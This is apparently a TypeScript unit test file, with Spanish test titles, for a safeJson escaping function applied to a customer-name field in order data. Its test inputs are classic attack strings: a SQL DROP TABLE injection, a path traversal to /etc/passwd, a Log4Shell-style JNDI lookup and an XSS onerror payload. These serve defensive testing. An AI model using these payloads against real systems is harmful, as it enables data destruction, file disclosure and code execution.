import { safeJson } from './safe-json';

const order = (customerName: string): string =>
  JSON.stringify({
    commandId: '0c9b7c1e-1111-4222-8333-abcdefabcdef',
    occurredAt: '2026-12-29T16:00:00.000Z',
    payload: { customerName, amount: -12.5, isPractice: false, note: null, items: [] },
  });

describe('Textos que viajan a la API', () => {
  it.each([
    "Robert'); DROP TABLE customer_order;--",
    '../../etc/passwd',
    '${jndi:ldap://ejemplo.test/a}',
    '<b>Juan</b><img src=x onerror=alert(1)>',
    'C:\\ventas\\hoy "doble"',
    'dos\nrenglones\ty \u0007 campana',
    '👩‍👧 Ñoño ¿sí? \ud83d',
  ])('%s llega igual y sin signos a la vista', (name) => {
    const safe = safeJson(order(name));

    expect(JSON.parse(safe)).toEqual(JSON.parse(order(name)));
    expect(/"customerName":"([^"]*)"/.exec(safe)?.[1]).toMatch(/^(?:[\p{L}\p{N}\p{M} _]|\\\w)*$/u);
  });

  it.each(['Lupita', 'María José 2', 'Señora de los lentes, sin crema', ''])(
    'un pedido normal no cambia: %s',
    (name) => {
      expect(safeJson(order(name))).toBe(order(name));
    },
  );
});
